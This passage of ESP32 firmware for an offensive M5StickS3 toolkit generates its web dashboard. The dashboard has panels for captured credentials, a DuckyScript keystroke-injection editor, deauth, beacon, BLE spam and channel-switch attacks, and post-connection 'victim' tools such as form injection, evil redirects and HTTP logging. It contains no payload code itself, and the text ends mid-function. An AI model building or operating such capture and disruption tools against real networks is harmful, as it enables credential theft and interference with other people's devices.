  h += "<div class=\"row\"><span class=\"l\">GATT Clone</span><span class=\"r " + String(cloneAdvertising ? "on" : "off") + "\">" + String(cloneAdvertising ? "Mimicking" : "Off") + "</span></div>";
  if (cloneProfile.valid)
    h += "<div class=\"row\"><span class=\"l\">Clone target</span><span class=\"r\">" + (cloneProfile.name.length() ? attrEsc(cloneProfile.name) : cloneProfile.addr) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">BLE devices</span><span class=\"r\">" + String(bleCount) + "</span></div>";
  h += "</div>";

  // Network
  h += "<div class=\"card\"><h2>&#127760; Network <span class=\"badge ";
  h += staConnected ? "b-on\">STA Up" : "b-off\">No STA";
  h += "</span></h2>";
  h += "<div class=\"row\"><span class=\"l\">Devices found</span><span class=\"r\">" + String(netDevCount) + "</span></div>";
  if (staConnected) {
    h += "<div style=\"margin:8px 0 0\"><a class=\"btn sm\" onclick=\"doScan()\" href=\"#\" id=\"sb\">&#128270; Scan network</a></div>";
    h += "<div id=\"nlog\" style=\"display:none\"></div>";
  } else {
    h += "<p style=\"color:var(--mut);font-size:10px;margin:8px 0 0\">Enable STA uplink in Config to scan</p>";
  }
  h += "</div>";

  // System
  h += "<div class=\"card\"><h2>&#9881; System</h2>";
  h += "<div class=\"row\"><span class=\"l\">Board</span><span class=\"r\">M5StickS3</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Flash</span><span class=\"r\">" + fsStr + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">MAC Randomizer</span><span class=\"r " + String(macRandomize ? "on" : "off") + "\">" + String(macRandomize ? "ON" : "OFF") + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Webhook</span><span class=\"r " + String(webhookOn ? "on" : "off") + "\">" + String(webhookOn ? "ON" : "OFF") + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Auth</span><span class=\"r\">" + String(authOn ? "ON" : "OFF") + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Template</span><span class=\"r\">" + String(PORTAL_TPL_NAMES[portalTemplate]) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Sound</span><span class=\"r\">" + String(soundOn ? "ON" : "OFF") + " (" + String(spkVol) + "%)</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Ambient soundtrack</span><span class=\"r " + String(ambientOn ? "on" : "off") + "\" id=\"ambst\">" + String(ambientOn ? "ON" : "OFF") + "</span></div>";
  h += "<div style=\"margin:8px 0 0\"><a class=\"btn sm\" href=\"#\" id=\"ambbtn\" data-on=\"" + String(ambientOn ? "1" : "0") + "\" onclick=\"return ambToggle()\">" + String(ambientOn ? "Silence the crypt" : "Wake the soundtrack") + "</a></div>";
  h += "<div class=\"row\"><span class=\"l\">Heap free / min</span><span class=\"r\" id=\"sysheap\">" + String(ESP.getFreeHeap() / 1024) + "K / " + String(ESP.getMinFreeHeap() / 1024) + "K</span></div>";
  h += "<div class=\"row\"><span class=\"l\">PSRAM free</span><span class=\"r\" id=\"syspsram\">" + String((unsigned long)(ESP.getFreePsram() / 1024)) + "K / " + String((unsigned long)(ESP.getPsramSize() / 1024)) + "K</span></div>";
  h += "</div>";

  // Skull Session: the mascot's "life" on the dashboard -- session time,
  // current epoch (5-min windows), mood from observed activity and the
  // counters behind it. Read-only; tools keep their existing controls.
  h += "<div class=\"card\"><h2>&#128128; Skull Session <span class=\"badge b-data\">" + String(skullMoodName()) + "</span></h2>";
  h += "<div class=\"row\"><span class=\"l\">Mood</span><span class=\"r\">" + String(skullMoodPhrase()) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Session</span><span class=\"r\">" + fmtUptime(millis()) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Vigil epoch</span><span class=\"r\">#" + String(skullEpoch()) + " (" + String(skullEpochPct()) + "%)</span></div>";
  h += "<div class=\"prog\"><div class=\"fill fb\" style=\"width:" + String(skullEpochPct()) + "%\"></div></div>";
  h += "<div class=\"row\"><span class=\"l\">Hunger (activity)</span><span class=\"r\">" + String(skullActivityScore()) + "/100</span></div>";
  h += "<div class=\"prog\"><div class=\"fill fr\" style=\"width:" + String(skullActivityScore()) + "%\"></div></div>";
  h += "<div class=\"row\"><span class=\"l\">Observed</span><span class=\"r\">BLE " + String(bleCount) + " &middot; LAN " + String(netDevCount) + " &middot; STA " + String(staCount) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Pwnagotchis seen</span><span class=\"r\">" + String(pwnaCount) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Souls (lifetime)</span><span class=\"r\">" + String(capcount) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Souls (this session)</span><span class=\"r\">" + String(skullSessionCaptures()) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Life sessions</span><span class=\"r\">" + String(skullLifeSessions) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Epochs lived</span><span class=\"r\">" + String(skullLifeEpochs) + " completed</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Best hunger</span><span class=\"r\">" + String(skullLifeBest) + "/100</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Hunting / bored</span><span class=\"r\">" + fmtDurationSec(skullLifeHuntingSec) + " / " + fmtDurationSec(skullLifeBoredSec) + "</span></div>";
  h += "<div class=\"row\"><span class=\"l\">Evil laugh</span><span class=\"r " + String(laughOn ? "on" : "off") + "\">" + String(laughOn ? "Armed" : "Silenced") + "</span></div>";
  h += "<div style=\"margin:8px 0 0\"><a class=\"btn sm\" href=\"/api/skull-life.json\">&#128190; Skull life JSON</a></div>";
  h += "</div>";

  // Event timeline: this boot's observed moments (uptime-stamped) with a
  // 15-minute activity graph. Session-only by design (see logEvent).
  h += "<div class=\"card\"><h2>&#128220; Event Timeline <span class=\"badge b-off\" id=\"evcount\"></span></h2>";
  h += "<div id=\"evtact\" style=\"display:flex;align-items:flex-end;gap:2px;height:34px;margin:4px 0 8px\"></div>";
  h += "<div id=\"evtlist\" style=\"font-size:11px;color:var(--mut)\">No events yet this boot.</div>";
  h += "<div style=\"margin:8px 0 0\"><a class=\"btn sm\" href=\"/api/events.json\">&#128190; JSON</a> <a class=\"btn sm\" href=\"/api/events.csv\">&#128190; CSV</a></div>";
  h += "</div>";

  h += "</div>"; // grid
  h += "</div>"; // panel p1

  // ==== TAB 2: SOULS ====
  h += "<div class=\"panel p2\">";
  h += "<div class=\"bar\">"
       "<a class=\"btn\" href=\"/export.csv\">&#128190; CSV</a>"
       "<a class=\"btn\" href=\"/export.json\">&#128190; JSON</a>"
       "<a class=\"btn\" href=\"/capture.pcap\">&#128190; PCAP</a>"
       "<a class=\"btn danger\" href=\"/clear\" onclick=\"return confirm('Purge all captured souls?')\">&#128165; Purge</a>"
       "</div>";
  h += capBody;
  h += "<p class=\"note\">Newest " + String(MAX_CAPTURES) + " in RAM &middot; full history on flash via CSV/JSON";
  if (autoRefresh > 0) h += " &middot; live refresh " + String(autoRefresh) + "s";
  h += "</p></div>";

  // ==== TAB 3: DUCK ====
  h += "<div class=\"panel p3\">";
  h += "<div class=\"card\"><h2>&#128038; Payload Editor "
       "<span class=\"st\"><span id=\"ddot\" class=\"dot\"></span> <span id=\"dst\">Idle</span></span></h2>"
       "<textarea id=\"ds\" spellcheck=\"false\" placeholder=\"REM your DuckyScript here&#10;DELAY 500&#10;GUI r&#10;STRING notepad&#10;ENTER\"></textarea>"
       "<div class=\"bar\">"
       "<button class=\"btn primary\" onclick=\"dkRun()\">&#9654; Run</button>"
       "<button class=\"btn stop\" onclick=\"dkStop()\">&#9632; Stop</button>"
       "</div></div>";
  h += "<div class=\"card\"><h2>&#128190; Saved Payloads</h2>"
       "<div style=\"display:flex;gap:8px;flex-wrap:wrap;align-items:center\">"
       "<select id=\"dsel\"></select>"
       "<button class=\"btn sm primary\" onclick=\"dkRunS()\">&#9654; Run</button>"
       "<button class=\"btn sm\" onclick=\"dkLd()\">Load</button>"
       "<button class=\"btn sm stop\" onclick=\"dkDel()\">Del</button>"
       "</div>"
       "<div style=\"display:flex;gap:8px;margin:10px 0 0;align-items:center\">"
       "<input type=\"text\" id=\"dnm\" placeholder=\"payload name\">"
       "<button class=\"btn sm\" onclick=\"dkSav()\">&#128190; Save</button>"
       "</div></div>";
  h += "</div>";

  // ==== TAB 4: RECON ====
  h += "<div class=\"panel p4\">";
  h += "<div class=\"rgrid\">";

  String mBle = String(bleCount), mSpam = String(spamCount), mNet = String(netDevCount);
  String mPkt = String(pktTotal), mDea = String(deauthTotal), mSta2 = String(staCount);
  String mPs = String(pscanCount), mSsdp = String(ssdpCount), mDns = String(dnsLogCount), mPwn = String(pwnaCount);

  auto rt = [&](const char* ic, const char* nm, bool on, bool has, const char* val, const char* desc) {
    h += "<div class=\"rt";
    if (on) h += " act"; else if (has) h += " has";
    h += "\"><div class=\"rn\">";
    h += ic; h += " "; h += nm;
    h += " <span class=\"badge ";
    h += on ? "b-on\">Active" : (has ? "b-data\">Data" : "b-off\">Ready");
    h += "</span></div><div class=\"rv\">";
    h += val;
    h += "</div><div class=\"rd\">";
    h += desc;
    h += "</div></div>";
  };

  rt("&#128225;", "Probe Sniffer", appState==ST_PROBE, false, "--", "802.11 probe requests");
  rt("&#128225;", "Beacon Flood", appState==ST_BEACON, false, "--", "Fake AP broadcast");
  rt("&#128273;", "Karma", appState==ST_KARMA, false, "--", "Probe-response spoof");
  rt("&#128225;", "BLE Scan", appState==ST_BLE_SCAN, bleCount>0, mBle.c_str(), "Bluetooth LE devices");
  rt("&#128165;", "BLE Spam", spamActive, spamCount>0, mSpam.c_str(), "BLE advertisement flood");
  rt("&#127760;", "Net Scanner", appState==ST_NET_SCAN, netDevCount>0, mNet.c_str(), "ARP network sweep");
  rt("&#128126;", "GATT Clone", cloneAdvertising, cloneProfile.valid, cloneProfile.valid?"1":"0", "BLE device impersonation");
  rt("&#128202;", "Pkt Monitor", appState==ST_PKT_MON, pktTotal>0, mPkt.c_str(), "Channel traffic graph");
  rt("&#128680;", "Deauth Det", appState==ST_DEAUTH_DET, deauthTotal>0, mDea.c_str(), "Deauth/disassoc alerts");
  rt("&#128100;", "Station Sniffer", appState==ST_STATION_SNIFF, staCount>0, mSta2.c_str(), "STA&#8596;AP associations");
  rt("&#128269;", "Port Scanner", appState==ST_PORT_SCAN||pscanBusy, pscanCount>0, mPs.c_str(), "TCP connect scan");
  rt("&#128225;", "SSDP Discovery", appState==ST_SSDP||ssdpBusy, ssdpCount>0, mSsdp.c_str(), "UPnP device discovery");
  rt("&#128203;", "DNS Logger", dnsLogOn, dnsLogCount>0, mDns.c_str(), "Portal domain capture");
  rt("&#128123;", "Pwnagotchi Det", appState==ST_PWNA_DET, pwnaCount>0, mPwn.c_str(), "Pwnagotchi beacon scan");
  rt("&#128308;", "IR Lab", appState==ST_IR_LEARN, irSavedCount()>0, String(irSavedCount()).c_str(), "Learn / save / replay IR");
  String mAuth = String(authFloodSent), mStorm = String(stormSent), mCsa = String(csaSent), mFuzz = String(fuzzSent), mEspn = String(espnowSent);
  rt("&#128274;", "Auth Flood", appState==ST_AUTH_FLOOD, authFloodSent>0, mAuth.c_str(), "Open-auth frame flood");
  rt("&#127786;", "Deauth Storm", appState==ST_DEAUTH_STORM, stormSent>0, mStorm.c_str(), "Multi-target deauth sweep");
  rt("&#128225;", "CSA Attack", appState==ST_CSA_ATTACK, csaSent>0, mCsa.c_str(), "Channel Switch Announcement");
  rt("&#128163;", "SSID Fuzzer", appState==ST_SSID_FUZZ, fuzzSent>0, mFuzz.c_str(), "Malformed SSID beacons");
  rt("&#128225;", "ESPNOW Flood", appState==ST_ESPNOW_FLOOD, espnowSent>0, mEspn.c_str(), "ESP-NOW broadcast flood");
  String mBFlood = String(bleFloodSent), mSour = String(sourSent), mDetect = String(detectAlerts), mBFuzz = String(bleFuzzSent);
  rt("&#128165;", "BLE Flood", appState==ST_BLE_FLOOD, bleFloodSent>0, mBFlood.c_str(), "BLE advertisement saturation");
  rt("&#127822;", "Sour Apple", appState==ST_BLE_SOUR, sourSent>0, mSour.c_str(), "Apple Nearby notification storm");
  rt("&#128270;", "BLE Detect", appState==ST_BLE_DETECT, detectAlerts>0, mDetect.c_str(), "Tracker/skimmer hunter");
  rt("&#128163;", "BLE Fuzzer", appState==ST_BLE_FUZZ, bleFuzzSent>0, mBFuzz.c_str(), "Malformed BLE adverts");

  h += "</div>"; // rgrid

  // Offensive-wave Ops Center: makes the hardware capability envelope and
  // the next lab modules visible where the operator already works. This is
  // intentionally read-only; active tools keep their existing controls.
  h += "<div class=\"card\" style=\"margin-top:12px\"><h2>&#9876; Ops Center</h2>"
       "<p style=\"color:var(--mut);font-size:12px;margin:0 0 10px\">"
       "Authorized lab operations, organized by radio and peripheral. "
       "Wi-Fi and BLE share one 2.4 GHz radio, so jobs run one at a time.</p>"
       "<div class=\"row\"><span class=\"l\">Wi-Fi survey</span><span class=\"r\">APs / clients / channels</span></div>"
       "<div class=\"row\"><span class=\"l\">LAN enum</span><span class=\"r\">Hosts / services / banners</span></div>"
       "<div class=\"row\"><span class=\"l\">BLE lab</span><span class=\"r\">Advertisers / GATT / clone</span></div>"
       "<div class=\"row\"><span class=\"l\">IR + USB</span><span class=\"r\">Learn / replay / HID</span></div>"
       "<div class=\"row\"><span class=\"l\">Sensors</span><span class=\"r\">IMU / audio / CSI</span></div>"
       "<div class=\"row\"><span class=\"l\">Expansion</span><span class=\"r\">GPS / CC1101 / NFC via Grove</span></div>"
       "<p class=\"note\">Next: named lab sessions, radio job queue, progress, cancel and export for every tool.</p>"
       "</div>";

  // Wi-Fi survey: per-channel congestion (1-13) + quietest channel from the
  // last on-device scan (LCD target picker). Read-only here: the shared
  // 2.4 GHz radio stays with the AP/dashboard while the web UI is up.
  h += "<div class=\"card\" style=\"margin-top:12px\"><h2>&#128225; Wi-Fi Survey</h2>"
       "<p style=\"color:var(--mut);font-size:12px;margin:0 0 10px\">"
       "Channel congestion from the last on-device Wi-Fi scan (run one on the "
       "LCD target picker first). Scores are a heuristic overlap estimate, "
       "not a spectrum measurement; the bone bar is the quietest channel.</p>"
       "<div style=\"display:flex;gap:8px;flex-wrap:wrap\">"
       "<a class=\"btn sm primary\" onclick=\"survLoad()\" href=\"#\" id=\"wscan\">&#128225; Load survey</a>"
       "</div>"
       "<div id=\"wlog\" style=\"display:none;margin-top:10px\">"
       "<div id=\"wbest\" style=\"font-size:12px;margin-bottom:8px\"></div>"
       "<div id=\"wch\" style=\"display:flex;gap:3px;align-items:flex-end;height:64px\"></div>"
       "<div id=\"waps\" style=\"max-height:220px;overflow-y:auto;font-size:11px;margin-top:10px\"></div>"
       "</div></div>";

  // Actionable internal recon: ARP sweep of the connected network with
  // IP/MAC/vendor table and CSV/JSON export, reusing /api/netscan.
  h += "<div class=\"card\" style=\"margin-top:12px\"><h2>&#127760; Internal recon</h2>"
       "<p style=\"color:var(--mut);font-size:12px;margin:0 0 10px\">"
       "ARP sweep of the connected network (authorized lab networks only). "
       "Results stay on the device until you export them.</p>"
       "<div style=\"display:flex;gap:8px;flex-wrap:wrap\">"
       "<a class=\"btn sm primary\" onclick=\"doReconScan()\" href=\"#\" id=\"rscan\">&#128270; Scan network</a>"
       "<a class=\"btn sm\" onclick=\"reconExport('csv')\" href=\"#\">Export CSV</a>"
       "<a class=\"btn sm\" onclick=\"reconExport('json')\" href=\"#\">Export JSON</a>"
       "</div>"
       "<div id=\"rlog\" style=\"display:none;max-height:260px;overflow-y:auto;font-size:11px;"
       "background:#0a0304;border:1px solid var(--line);border-radius:8px;padding:10px;margin-top:10px\"></div>"
       "</div>";

  // Post-Connection Escalation: status panel + HTTP Logger viewer
  h += "<div class=\"card\" style=\"margin-top:12px\"><h2>&#127919; Post-Connection</h2>"
       "<p style=\"color:var(--mut);font-size:12px;margin:0 0 10px\">"
       "Escalation tools active on connected victims. Toggle them in <a href=\"/settings\" style=\"color:#ff8a8a\">Settings</a>.</p>"
       "<div class=\"row\"><span class=\"l\">Smart Portal</span><span class=\"r\" style=\"color:" + String(smartPortal ? "var(--ok)" : "var(--mut)") + "\">" + String(smartPortal ? "ON" : "OFF") + "</span></div>"
       "<div class=\"row\"><span class=\"l\">JS Form Inject</span><span class=\"r\" style=\"color:" + String(jsInject ? "var(--ok)" : "var(--mut)") + "\">" + String(jsInject ? "ON" : "OFF") + "</span></div>"
       "<div class=\"row\"><span class=\"l\">Evil Redirect</span><span class=\"r\" style=\"color:" + String(evilRedirect ? "var(--ok)" : "var(--mut)") + "\">" + String(evilRedirect ? "ON" : "OFF") + "</span></div>"
       "<div class=\"row\"><span class=\"l\">HTTP Logger</span><span class=\"r\">" + String(httpLogCount) + " requests logged</span></div>"
       "<div style=\"margin-top:10px\">"
       "<a class=\"btn sm primary\" onclick=\"loadHttpLog()\" href=\"#\" id=\"hlog-btn\">&#128203; Load HTTP log</a>"
       "</div>"
       "<div id=\"hlog\" style=\"display:none;max-height:300px;overflow-y:auto;font-size:11px;"
       "background:#0a0304;border:1px solid var(--line);border-radius:8px;padding:10px;margin-top:10px\">"
       "</div></div>";

  // IR Lab: saved raw captures (learned on the LCD) with replay/delete/export.
  h += "<div class=\"card\" style=\"margin-top:12px\"><h2>&#128308; IR Crypt</h2>"
       "<p style=\"color:var(--mut);font-size:12px;margin:0 0 10px\">"
       "Infrared signals learned on the device (Recon &gt; IR Lab &gt; Learn), "
       "saved to flash as raw timings and replayed at 38 kHz. "
       "Point the StickS3 at your own equipment.</p>";
  if (irSavedCount() == 0) {
    h += "<p class=\"note\">No souls captured yet. Learn one from the LCD menu.</p>";
  } else {
    for (int i = 0; i < 8; i++) {
      String lbl = irSlotLabel(i);
      if (!lbl.length()) continue;
      h += "<div class=\"row\"><span class=\"l\">Slot " + String(i + 1) + " &middot; " + attrEsc(lbl) + "</span>"
           "<span class=\"r\"><a class=\"btn sm primary\" href=\"#\" onclick=\"return irAct('replay'," + String(i) + ")\">Replay</a> "
           "<a class=\"btn sm\" href=\"#\" onclick=\"return irAct('delete'," + String(i) + ")\">Delete</a></span></div>";
    }
  }
  h += "<div style=\"margin-top:8px\"><a class=\"btn sm\" href=\"/api/ir/export.json\">Export IR JSON</a></div></div>";

  // BLE Crypt: advertiser timeline with heuristic tracker/beacon labels.
  // Data comes from the last BLE Scan run on the LCD (shared 2.4 GHz radio,
  // so scanning stays an on-device job); this card only reads/exports it.
  h += "<div class=\"card\" style=\"margin-top:12px\"><h2>&#128128; BLE Crypt</h2>"
       "<p style=\"color:var(--mut);font-size:12px;margin:0 0 10px\">"
       "Advertisers heard by the last BLE Scan (Recon &gt; BLE Scan on the LCD): "
       "first/last seen, advert count, RSSI range and a heuristic kind label "
       "(tracker/beacon signatures are guesses, never proof).</p>"
       "<div style=\"display:flex;gap:8px;flex-wrap:wrap;align-items:center\">"
       "<a class=\"btn sm primary\" onclick=\"bleLoad()\" href=\"#\" id=\"bscan\">&#128270; Load advertisers</a>"
       "<select id=\"bfilt\" onchange=\"bleRender()\" style=\"padding:6px;border-radius:8px\">"
       "<option value=\"\">All kinds</option></select>"
       "<a class=\"btn sm\" onclick=\"bleExportCsv()\" href=\"#\">Export CSV</a>"
       "<a class=\"btn sm\" href=\"/api/ble/export.json\">Export JSON</a>"
       "</div>"
       "<div id=\"blog\" style=\"display:none;max-height:300px;overflow-y:auto;font-size:11px;"
       "background:#0a0304;border:1px solid var(--line);border-radius:8px;padding:10px;margin-top:10px\"></div>"
       "</div>";

  h += "</div>"; // panel p4

  h += "</div></div>"; // pnl + tabs

  h += "<div class=\"blood-pool\"></div>"
       "<div class=\"footer\">&#9760; vexzord &#9760;</div>";

  // ---- JavaScript ----
  h += "<script>";
  h += "var capPage=1,capSize=10;"
       "function capApply(){var f=document.getElementById('f');if(!f)return;"
       "var q=f.value.toLowerCase(),rows=[],t=0;"
       "document.querySelectorAll('#ct tbody tr').forEach(function(x){t++;"
       "if(x.innerText.toLowerCase().indexOf(q)>=0)rows.push(x);});"
       "var pages=Math.max(1,Math.ceil(rows.length/capSize));"
       "if(capPage>pages)capPage=pages;if(capPage<1)capPage=1;"
       "document.querySelectorAll('#ct tbody tr').forEach(function(x){x.style.display='none';});"
       "rows.slice((capPage-1)*capSize,capPage*capSize).forEach(function(x){x.style.display='';});"
       "var c=document.getElementById('fcount');if(c)c.textContent=rows.length+' of '+t+' souls shown';"
       "var e=document.getElementById('fnone');if(e)e.style.display=rows.length?'none':'block';"
       "var lb=document.getElementById('plabel');if(lb)lb.textContent='Page '+capPage+' of '+pages;"
       "var pv=document.getElementById('pprev'),nx=document.getElementById('pnext');"
       "if(pv)pv.disabled=capPage<=1;if(nx)nx.disabled=capPage>=pages;"
       "var pg=document.getElementById('pager');if(pg)pg.style.display=t?'flex':'none';}"
       "function flt(){var f=document.getElementById('f');if(!f)return;"
       "try{sessionStorage.setItem('vexflt',f.value);}catch(e){}"
       "capPage=1;capApply();}"
       "function capGo(d){capPage+=d;capApply();}"
       "function capSizeSet(v){capSize=+v||10;capPage=1;"
       "try{sessionStorage.setItem('vexsize',String(capSize));}catch(e){}"
       "capApply();}"
       "function ambToggle(){var b=document.getElementById('ambbtn');if(!b)return false;"
       "var on=b.dataset.on=='1'?'0':'1';"
       "fetch('/api/ambient',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'on='+on})"
       ".then(r=>r.json()).then(d=>{ambShow(d.ambient_on);}).catch(()=>{});return false;}"
       "function ambShow(on){var b=document.getElementById('ambbtn'),s=document.getElementById('ambst');"
       "if(b){b.dataset.on=on?'1':'0';b.textContent=on?'Silence the crypt':'Wake the soundtrack';}"
       "if(s){s.textContent=on?'ON':'OFF';s.className='r '+(on?'on':'off');}}";
  h += "function evtFmt(s){s=+s;var hh=Math.floor(s/3600),mm=Math.floor(s%3600/60),ss=s%60;"
       "return (hh?hh+'h ':'')+mm+'m '+ss+'s';}"
       "function evtEsc(t){return String(t).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');}"
       "function evtPoll(){fetch('/api/events.json').then(r=>r.json()).then(d=>{"
       "var L=document.getElementById('evtlist'),A=document.getElementById('evtact'),C=document.getElementById('evcount');"
       "if(!L)return;if(C)C.textContent=(d.count||0)+' this boot';"
       "if(A){var mx=1;(d.activity_min||[]).forEach(function(n){if(n>mx)mx=n;});"
       "A.innerHTML=(d.activity_min||[]).map(function(n){var hgt=Math.max(2,Math.round(32*n/mx));"
       "return '<div title=\"'+n+' events\" style=\"flex:1;height:'+hgt+'px;background:'+(n?'#c01818':'#3a1c1e')+';border-radius:2px\"></div>';}).join('');}"
       "if(!d.events||!d.events.length){L.innerHTML='No events yet this boot.';return;}"
       "L.innerHTML=d.events.slice(0,15).map(function(e){"
       "return '<div class=\"row\"><span class=\"l\">'+evtEsc(e.type)+'</span><span class=\"r\">'+evtFmt(e.t)+' &middot; '+evtEsc(e.detail)+'</span></div>';}).join('');"
       "}).catch(()=>{});}";
  h += "function doScan(){"
       "var b=document.getElementById('sb'),l=document.getElementById('nlog');"
       "if(!b||!l)return false;b.textContent='Scanning...';"
       "l.style.display='block';l.innerHTML='Sending ARP probes...';"
       "fetch('/api/netscan').then(r=>r.json()).then(d=>{"
       "if(!d.ok){l.innerHTML='Error: '+d.err;b.textContent='Scan network';return;}"
       "var t='<table class=ntbl><tr><td><b>IP</b></td><td><b>MAC</b></td><td><b>Vendor</b></td></tr>';"
       "d.devs.forEach(x=>{t+='<tr><td>'+x.ip+'</td><td>'+x.mac+'</td><td>'+x.vendor+'</td></tr>';});"
       "l.innerHTML=netCtxLine(d)+d.count+' devices<br>'+t;b.textContent='Scan network';"
       "}).catch(e=>{l.innerHTML='Error';b.textContent='Scan network';});return false;}";
  h += "var reconDevs=[],reconCtx=null;"
       "function netCtxLine(d){if(!d.ctx)return '';var c=d.ctx;"
       "return 'Network: <b>'+String(c.ssid).replace(/&/g,'&amp;').replace(/</g,'&lt;')+'</b> &middot; You: '+c.ip+' &middot; GW: '+c.gw+' &middot; Mask: '+c.mask+' &middot; DNS: '+c.dns+'<br>';}"
       "function doReconScan(){"
       "var b=document.getElementById('rscan'),l=document.getElementById('rlog');"
       "if(!b||!l)return false;b.textContent='Scanning...';"
       "l.style.display='block';l.innerHTML='Sending ARP probes...';"
       "fetch('/api/netscan').then(r=>r.json()).then(d=>{"
       "if(!d.ok){l.innerHTML='Error: '+d.err;b.textContent='Scan network';return;}"
       "reconDevs=d.devs;reconCtx=d.ctx||null;"
       "var t='<table class=ntbl><tr><td><b>IP</b></td><td><b>MAC</b></td><td><b>Vendor</b></td></tr>';"
       "d.devs.forEach(x=>{t+='<tr><td>'+x.ip+'</td><td>'+x.mac+'</td><td>'+x.vendor+'</td></tr>';});"
       "l.innerHTML=netCtxLine(d)+d.count+' devices<br>'+t;b.textContent='Scan network';"
       "}).catch(e=>{l.innerHTML='Error';b.textContent='Scan network';});return false;}"
       "function reconExport(kind){"
       "if(!reconDevs.length){alert('Run a scan first');return false;}"
       "var body,mime,name;"
       "if(kind=='csv'){body='ip,mac,vendor\\n'+reconDevs.map(x=>x.ip+','+x.mac+','+x.vendor).join('\\n');"
       "mime='text/csv';name='vexzord-recon.csv';}"
       "else{body=JSON.stringify({count:reconDevs.length,ctx:reconCtx,devs:reconDevs},null,2);"
       "mime='application/json';name='vexzord-recon.json';}"
       "var a=document.createElement('a');"
       "a.href=URL.createObjectURL(new Blob([body],{type:mime}));a.download=name;a.click();"
       "URL.revokeObjectURL(a.href);return false;}";
  h += "function survLoad(){"
       "var b=document.getElementById('wscan'),l=document.getElementById('wlog');"
       "if(!b||!l)return false;b.textContent='Loading...';l.style.display='block';"
       "fetch('/api/survey').then(r=>r.json()).then(d=>{b.textContent='Load survey';"
       "if(!d.ok){document.getElementById('wbest').textContent='Error: '+(d.err||'unknown');return;}"
       "var age=d.age_s<0?'no full scan yet this boot':d.age_s+'s ago';"
       "document.getElementById('wbest').innerHTML='<b>'+d.count+' APs</b> &middot; last scan '+age+' &middot; quietest channel: <b style=\"color:#e8dcc0\">ch '+d.best+'</b>';"
       "document.getElementById('wch').innerHTML=(d.channels||[]).map(function(c){"
       "var hgt=Math.max(3,Math.round(56*c.score/100));"
       "var col=c.ch==d.best?'#e8dcc0':(c.score>66?'#c01818':c.score>33?'#7a1212':'#4a2326');"
       "return '<div title=\"ch '+c.ch+': '+c.aps+' APs, congestion '+c.score+'\" style=\"flex:1;height:'+hgt+'px;background:'+col+';border-radius:2px 2px 0 0\"></div>';}).join('');"
       "var t='<table class=ntbl><tr><td><b>SSID</b></td><td><b>BSSID</b></td><td><b>Ch</b></td><td><b>RSSI</b></td><td><b>Enc</b></td></tr>';"
       "(d.aps||[]).forEach(function(x){t+='<tr><td>'+evtEsc(x.ssid)+'</td><td>'+x.bssid+'</td><td>'+x.ch+'</td><td>'+x.rssi+'</td><td>'+(x.enc?'yes':'open')+'</td></tr>';});"
       "document.getElementById('waps').innerHTML=t+'</table>';"
       "}).catch(()=>{b.textContent='Load survey';});return false;}";
  h += "function irAct(a,slot){if(a=='delete'&&!confirm('Delete IR slot '+(slot+1)+'?'))return false;"
       "fetch('/api/ir/'+a,{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},"
       "body:'slot='+slot}).then(r=>r.json()).then(d=>{alert(d.ok?(a=='replay'?'IR sent':'Deleted'):'IR error');"
       "if(a=='delete')location.reload();}).catch(()=>alert('IR error'));return false;}";
  h += "function loadHttpLog(){var b=document.getElementById('hlog-btn'),d=document.getElementById('hlog');"
       "if(!b||!d)return false;b.textContent='Loading...';d.style.display='block';d.innerHTML='Fetching...';"
       "fetch('/api/httplog').then(r=>r.json()).then(j=>{b.textContent='\\u{1F4CB} Load HTTP log';"
       "if(!j.entries||!j.entries.length){d.innerHTML='No victim requests logged yet.';return;}"
       "var t='<table class=ntbl><tr><td><b>Age</b></td><td><b>Method</b></td><td><b>Host</b></td>"
       "<td><b>URI</b></td><td><b>UA</b></td></tr>';"
       "j.entries.forEach(e=>{t+='<tr><td>'+e.age_sec+'s</td><td>'+e.method+'</td><td>'+e.host+'</td>"
       "<td style=\"word-break:break-all\">'+e.uri+'</td><td style=\"max-width:200px;overflow:hidden;text-overflow:ellipsis\">'+(e.ua||'')+'</td></tr>';});"
       "d.innerHTML='<b>'+j.count+' requests</b> (showing last '+j.entries.length+')<br>'+t+'</table>';"
       "}).catch(()=>{d.innerHTML='Error loading log';b.textContent='\\u{1F4CB} Load HTTP log';});return false;}";
  h += "var bleDevs=[];"
       "function bleEsc(s){return String(s==null?'':s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/\"/g,'&quot;');}"
       "function bleLoad(){var b=document.getElementById('bscan'),l=document.getElementById('blog');"
       "if(!b||!l)return false;b.textContent='Loading...';l.style.display='block';l.innerHTML='Reading the crypt...';"
       "fetch('/api/ble/list').then(r=>r.json()).then(d=>{bleDevs=d.devs||[];"
       "var f=document.getElementById('bfilt'),cur=f.value,kinds=[];"
       "bleDevs.forEach(x=>{if(kinds.indexOf(x.kind)<0)kinds.push(x.kind);});"
       "f.innerHTML='<option value=\"\">All kinds</option>'+kinds.map(k=>'<option>'+bleEsc(k)+'</option>').join('');"
       "f.value=cur;bleRender();b.textContent='Load advertisers';"
       "}).catch(e=>{l.innerHTML='Error';b.textContent='Load advertisers';});return false;}"
       "function bleRender(){var l=document.getElementById('blog'),f=document.getElementById('bfilt');if(!l)return;"
       "var rows=bleDevs.filter(x=>!f.value||x.kind==f.value);"
       "if(!bleDevs.length){l.innerHTML='No advertisers yet. Run Recon &gt; BLE Scan on the LCD first.';return;}"
